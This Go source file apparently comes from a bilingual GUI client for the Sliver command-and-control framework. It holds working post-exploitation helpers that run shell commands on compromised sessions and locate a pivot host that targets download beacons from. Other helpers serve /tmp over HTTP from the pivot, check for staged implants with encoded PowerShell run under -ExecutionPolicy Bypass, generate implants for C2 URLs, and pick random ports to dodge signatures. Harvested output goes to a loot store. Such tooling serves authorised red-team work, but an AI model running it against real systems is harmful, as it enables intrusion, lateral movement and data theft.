package app

import (
	"encoding/base64"
	"fmt"
	"net"
	"net/url"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Helpers ──────────────────────────────────────────────────────────────────

// requireSession verifies the ID is a live interactive session and returns it.
// Script recipes drive the agent through immediate RPCs (Execute, Impersonate,
// …) which only work on sessions; a beacon queues tasks with delayed output and
// would look hung. Returning a clear error here beats a cryptic RPC failure.
func (a *App) requireSession(sessionID string) (*clientpb.Session, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, err
	}
	sessions, err := client.ListSessions(a.ctx)
	if err != nil {
		return nil, err
	}
	for _, s := range sessions {
		if s.ID == sessionID {
			return s, nil
		}
	}
	short := sessionID
	if len(short) > 8 {
		short = short[:8]
	}
	return nil, fmt.Errorf(a.uiText("agent %s is not an interactive session — Script Manager recipes need a session (a beacon queues tasks with delayed output). Interact via a session, or task the beacon from its own console", "代理 %s 不是交互会话 — 脚本管理器配方需要会话（信标会排队执行任务并延迟输出）。请通过会话交互，或在信标自己的控制台中下发任务"), short)
}

// executeShellCmd runs a shell command on the agent and returns its combined
// output plus a real error. A non-nil error means the command did not execute
// (no client, not a session, RPC failure) — callers must surface that instead of
// reporting a misleading Success. In-band output (stdout+stderr) is returned
// even on success so recipes can show what happened.
func (a *App) executeShellCmd(sessionID, cmd string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	// Resolve the session once (also rejects beacons) and pick the right shell —
	// Windows scripts need cmd.exe, Linux/macOS need /bin/sh.
	sess, err := a.requireSession(sessionID)
	if err != nil {
		return "", err
	}
	exePath := "/bin/sh"
	args := []string{"-c", cmd}
	if strings.Contains(strings.ToLower(sess.OS), "windows") {
		exePath = "cmd.exe"
		args = []string{"/c", cmd}
	}
	resp, err := client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    exePath,
		Args:    args,
		Output:  true,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", err
	}
	out := decodeText(resp.Stdout, sess.Locale)
	if len(resp.Stderr) > 0 {
		if out != "" {
			out += "\n"
		}
		out += decodeText(resp.Stderr, sess.Locale)
	}
	return out, nil
}

// getPivotInternalIP returns the pivot session's private LAN IPv4 — the host the
// target will wget the beacon from. It returns an error (rather than guessing a
// hardcoded address) when no private IP can be found, so the SSH-deploy chain
// fails loudly instead of silently pointing the target at the wrong host.
func (a *App) getPivotInternalIP(sessionID string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}
	resp, err := client.RPC.Ifconfig(a.ctx, &sliverpb.IfconfigReq{
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return "", fmt.Errorf(a.uiText("ifconfig on pivot failed: %v", "在 Pivot 上执行 ifconfig 失败：%v"), err)
	}
	for _, iface := range resp.NetInterfaces {
		for _, addr := range iface.IPAddresses {
			ipStr := strings.Split(addr, "/")[0]
			ip := net.ParseIP(ipStr)
			if ip == nil || ip.To4() == nil {
				continue // skip IPv6 / unparseable
			}
			if ip.IsLoopback() || ip.IsLinkLocalUnicast() {
				continue
			}
			if ip.IsPrivate() { // 10/8, 172.16/12, 192.168/16
				return ipStr, nil
			}
		}
	}
	return "", fmt.Errorf("%s", a.uiText("no private LAN IPv4 found on the pivot session — specify the pivot IP manually", "Pivot 会话上未找到私有 LAN IPv4 — 请手动指定 Pivot IP"))
}

func filepath_Base(path string) string {
	path = strings.ReplaceAll(path, "\\", "/")
	parts := strings.Split(path, "/")
	if len(parts) > 0 && parts[len(parts)-1] != "" {
		return parts[len(parts)-1]
	}
	return path
}

func readLocalFile(path string) ([]byte, error) {
	return os.ReadFile(path)
}

// targetFileExists reports whether winPath exists on the (Windows) session. Used
// by recipes that launch a pre-staged beacon so they fail with a clear message
// instead of silently doing nothing when no implant was staged.
// Uses powershell.exe -EncodedCommand Test-Path to avoid cmd.exe CLIXML/progress-
// stream noise that was swamping the __EXISTS__ marker in the old implementation.
func (a *App) targetFileExists(sessionID, winPath string) bool {
	psScript := fmt.Sprintf(
		`if (Test-Path -LiteralPath '%s') { Write-Host '__EXISTS__' } else { Write-Host '__MISSING__' }`,
		strings.ReplaceAll(winPath, "'", "''"),
	)
	var utf16 []byte
	for _, r := range psScript {
		utf16 = append(utf16, byte(r), byte(r>>8))
	}
	enc := base64.StdEncoding.EncodeToString(utf16)
	psCmd := fmt.Sprintf("powershell.exe -ExecutionPolicy Bypass -NoProfile -EncodedCommand %s", enc)
	out, err := a.executeShellCmd(sessionID, psCmd)
	if err != nil {
		// Fallback: plain cmd.exe check
		out2, err2 := a.executeShellCmd(sessionID, fmt.Sprintf(`if exist "%s" (echo __EXISTS__) else (echo __MISSING__)`, winPath))
		if err2 != nil {
			return false
		}
		return strings.Contains(out2, "__EXISTS__")
	}
	return strings.Contains(out, "__EXISTS__")
}

// snapshotAgentIDs returns the set of current session+beacon IDs, used to detect
// a newly checked-in agent after a spawn.
func (a *App) snapshotAgentIDs() map[string]bool {
	ids := map[string]bool{}
	client, err := a.requireClient()
	if err != nil {
		return ids
	}
	if ss, e := client.RPC.GetSessions(a.ctx, &commonpb.Empty{}); e == nil {
		for _, s := range ss.Sessions {
			ids[s.ID] = true
		}
	}
	if bb, e := client.RPC.GetBeacons(a.ctx, &commonpb.Empty{}); e == nil {
		for _, b := range bb.Beacons {
			ids[b.ID] = true
		}
	}
	return ids
}

// waitForNewAgent polls sessions+beacons up to timeout for an agent whose ID is
// not in 'before', returning a short human description if one appears (empty if
// none checks in — e.g. a beacon whose interval hasn't elapsed yet).
func (a *App) waitForNewAgent(before map[string]bool, timeout time.Duration) string {
	client, err := a.requireClient()
	if err != nil {
		return ""
	}
	deadline := time.Now().Add(timeout)
	for {
		if ss, e := client.RPC.GetSessions(a.ctx, &commonpb.Empty{}); e == nil {
			for _, s := range ss.Sessions {
				if !before[s.ID] {
					return fmt.Sprintf(a.uiText("session %.8s on %s (%s)", "会话 %.8s（%s，%s）"), s.ID, s.Hostname, s.Username)
				}
			}
		}
		if bb, e := client.RPC.GetBeacons(a.ctx, &commonpb.Empty{}); e == nil {
			for _, b := range bb.Beacons {
				if !before[b.ID] {
					return fmt.Sprintf(a.uiText("beacon %.8s on %s (%s)", "信标 %.8s（%s，%s）"), b.ID, b.Hostname, b.Username)
				}
			}
		}
		if time.Now().After(deadline) {
			return ""
		}
		time.Sleep(1 * time.Second)
	}
}

// pivotHTTPPort picks a pseudo-random high port for the pivot's temporary HTTP
// server. A hardcoded port collides across repeated runs and is trivially
// signatured; a fresh port each time avoids both.
func pivotHTTPPort() int {
	return 20000 + int(time.Now().UnixNano()%40000)
}

// pivotServeCmd builds a background HTTP server command for /tmp on the pivot,
// trying python3 → python → python2 → busybox so it works regardless of what
// interpreter the host ships (not every box has python3).
func pivotServeCmd(port int) string {
	return fmt.Sprintf(
		"cd /tmp && { python3 -m http.server %d || python -m http.server %d || python2 -m SimpleHTTPServer %d || busybox httpd -f -p %d ; } >/dev/null 2>&1 &",
		port, port, port, port)
}

// checkListenerPorts returns a human-readable warning if none of the given C2
// URLs have a matching running listener port on the teamserver. Empty string
// means a viable listener is up (or we couldn't resolve any port, in which case
// we do not block). This is what turns a silent no-show spawn into an actionable
// error instead of "will appear shortly" for an implant that can never check in.
func (a *App) checkListenerPorts(c2URLs []string) string {
	lang := a.currentLanguage()
	client, err := a.requireClient()
	if err != nil {
		return err.Error()
	}
	jobs, err := client.RPC.GetJobs(a.ctx, &commonpb.Empty{})
	if err != nil {
		return "" // can't list jobs — don't block the spawn on our own check
	}

	livePorts := map[uint32]bool{}
	var have []string
	for _, j := range jobs.Active {
		if j.Port != 0 {
			livePorts[j.Port] = true
		}
		have = append(have, fmt.Sprintf("%s:%d", strings.ToLower(j.Name), j.Port))
	}

	// Match by port (the strongest signal — e.g. a C2 on :31337 with no listener
	// there). Only warn when we positively know no port matches.
	var wanted []string
	sawPort := false
	for _, cu := range c2URLs {
		u, perr := url.Parse(cu)
		if perr != nil || u.Port() == "" {
			continue
		}
		p64, cerr := strconv.ParseUint(u.Port(), 10, 32)
		if cerr != nil {
			continue
		}
		sawPort = true
		wanted = append(wanted, cu)
		if livePorts[uint32(p64)] {
			return "" // a listener is bound on this C2 port
		}
	}
	if !sawPort {
		return "" // couldn't resolve any port — don't block
	}
	return fmt.Sprintf(localizedText(lang,
		"target C2 %s but no listener is running on that port.\nActive listeners: %s.\nStart a matching listener (Listeners panel, or e.g. `mtls <port>` in the server console) or use a C2 that matches a live listener.",
		"目标 C2 为 %s，但对应端口上没有正在运行的监听器。\n活动监听器：%s。\n请启动匹配的监听器（“监听器”面板，或在服务器控制台中使用 `mtls <port>`），或改用与活动监听器匹配的 C2。"),
		strings.Join(wanted, ", "), strings.Join(have, ", "))
}

// checkProfileListener is the profile-name form of checkListenerPorts: it loads
// the profile and checks all of its C2 endpoints.
func (a *App) checkProfileListener(profileName string) string {
	config, err := a.profileConfig(profileName)
	if err != nil {
		return fmt.Sprintf(a.uiText("failed to load profile '%s': %v", "加载配置 '%s' 失败：%v"), profileName, err)
	}
	var urls []string
	for _, c2 := range config.C2 {
		urls = append(urls, c2.URL)
	}
	return a.checkListenerPorts(urls)
}

// autoGenerate builds a fresh implant. profileOrURL may be EITHER a saved
// profile name (resolved via profileConfig) OR a raw C2 URL like
// "mtls://10.10.10.1:8443" (built directly). The URL form is what the remote
// spawn recipes (ScriptSpawnLinux/Windows) pass; the profile form is what the
// local spawn passes.
func (a *App) autoGenerate(osTarget, arch, profileOrURL string, isBeacon bool) ([]byte, string, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, "", err
	}

	if profileOrURL == "" {
		return nil, "", fmt.Errorf("%s", a.uiText("a profile name or C2 URL is required", "配置名称或 C2 URL 不能为空"))
	}

	var config *clientpb.ImplantConfig
	if strings.Contains(profileOrURL, "://") {
		// Raw C2 URL — build a config directly (no saved profile needed).
		config, err = a.buildImplantConfig(GenerateRequest{
			GOOS:   osTarget,
			GOARCH: arch,
			Format: "exe",
			C2URL:  profileOrURL,
			Beacon: isBeacon,
		})
		if err != nil {
			return nil, "", err
		}
	} else {
		config, err = a.profileConfig(profileOrURL)
		if err != nil {
			return nil, "", fmt.Errorf(a.uiText("failed to load profile '%s': %v", "加载配置 '%s' 失败：%v"), profileOrURL, err)
		}
	}

	prepareAutoGenerateConfig(config, osTarget, arch, isBeacon)

	generated, err := client.RPC.Generate(a.ctx, &clientpb.GenerateReq{Config: config})
	if err != nil {
		return nil, "", fmt.Errorf(a.uiText("generate from '%s' failed: %v", "从 '%s' 生成失败：%v"), profileOrURL, err)
	}
	if generated.File == nil || len(generated.File.Data) == 0 {
		return nil, "", fmt.Errorf(a.uiText("generate returned empty implant (source: %s)", "生成结果为空植入体（来源：%s）"), profileOrURL)
	}

	implantName := fmt.Sprintf("spawn_%d", time.Now().UnixNano()%1000000)
	return generated.File.Data, implantName, nil
}

func prepareAutoGenerateConfig(config *clientpb.ImplantConfig, osTarget, arch string, isBeacon bool) {
	// Override the OS/Arch based on what the user requested via spawn.
	if osTarget != "" {
		config.GOOS = osTarget
	}
	if arch != "" {
		config.GOARCH = arch
	}
	config.IsBeacon = isBeacon
	if isBeacon && config.BeaconInterval <= 0 {
		// A profile built for session mode has no timing; use the same legacy
		// defaults as a raw auto-generate request.
		config.BeaconInterval = 60 * int64(time.Second)
		if config.BeaconJitter == 0 {
			config.BeaconJitter = 30 * int64(time.Second)
		}
	}
	// Spawn needs an executable regardless of the saved profile format. Normalize
	// only the cloned config returned by profileConfig, preserving all other
	// endpoints and generation options.
	applyOutputFormat(config, clientpb.OutputFormat_EXECUTABLE, false)
}

// findListenerURL finds a running listener of the given type and returns its C2 URL.
//
//nolint:unused // helper for upcoming spawn/jump flows that build against a live listener
func (a *App) findListenerURL(listenerType string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}

	jobs, err := client.RPC.GetJobs(a.ctx, &commonpb.Empty{})
	if err != nil {
		return "", fmt.Errorf(a.uiText("cannot list jobs: %v", "无法列出作业：%v"), err)
	}

	listenerType = strings.ToLower(listenerType)

	for _, job := range jobs.Active {
		jobName := strings.ToLower(job.Name)
		// Match listener type
		matched := false
		switch listenerType {
		case "mtls", "tls":
			matched = strings.Contains(jobName, "mtls") || strings.Contains(jobName, "mutual")
		case "http":
			matched = strings.Contains(jobName, "http") && !strings.Contains(jobName, "https")
		case "https":
			matched = strings.Contains(jobName, "https")
		case "dns":
			matched = strings.Contains(jobName, "dns")
		case "wg", "wireguard":
			matched = strings.Contains(jobName, "wg") || strings.Contains(jobName, "wireguard")
		default:
			// Try exact match
			matched = strings.Contains(jobName, listenerType)
		}

		if matched {
			host := "0.0.0.0"
			port := job.Port
			// Build URL
			proto := listenerType
			if proto == "tls" {
				proto = "mtls"
			}
			return fmt.Sprintf("%s://%s:%d", proto, host, port), nil
		}
	}

	return "", fmt.Errorf(a.uiText("no active '%s' listener found. Start one first (Listeners panel or: mtls/http/https/dns in Server console)", "未找到活动的 '%s' 监听器。请先启动监听器（“监听器”面板，或在服务器控制台中使用 mtls/http/https/dns）"), listenerType)
}

func (a *App) saveHarvestToLoot(sessionID, scriptName, output string) string {
	if strings.TrimSpace(output) == "" {
		return ""
	}
	client, err := a.requireClient()
	if err != nil {
		return ""
	}
	shortID := sessionID
	if len(shortID) > 8 {
		shortID = shortID[:8]
	}
	lootName := fmt.Sprintf("harvest-%s-%s-%d.txt", scriptName, shortID, time.Now().Unix())
	_, err = client.RPC.LootAdd(a.ctx, &clientpb.Loot{
		Name: lootName,
		File: &commonpb.File{
			Name: lootName,
			Data: []byte(output),
		},
	})
	if err != nil {
		return fmt.Sprintf(a.uiText("\n[!] Failed to save harvest to Loot: %v", "\n[!] 将收集结果保存到战利品库失败：%v"), err)
	}
	return fmt.Sprintf(a.uiText("\n[+] Harvest output saved to Teamserver Loot as '%s'", "\n[+] 收集输出已保存到 Teamserver 战利品库，文件名 '%s'"), lootName)
}
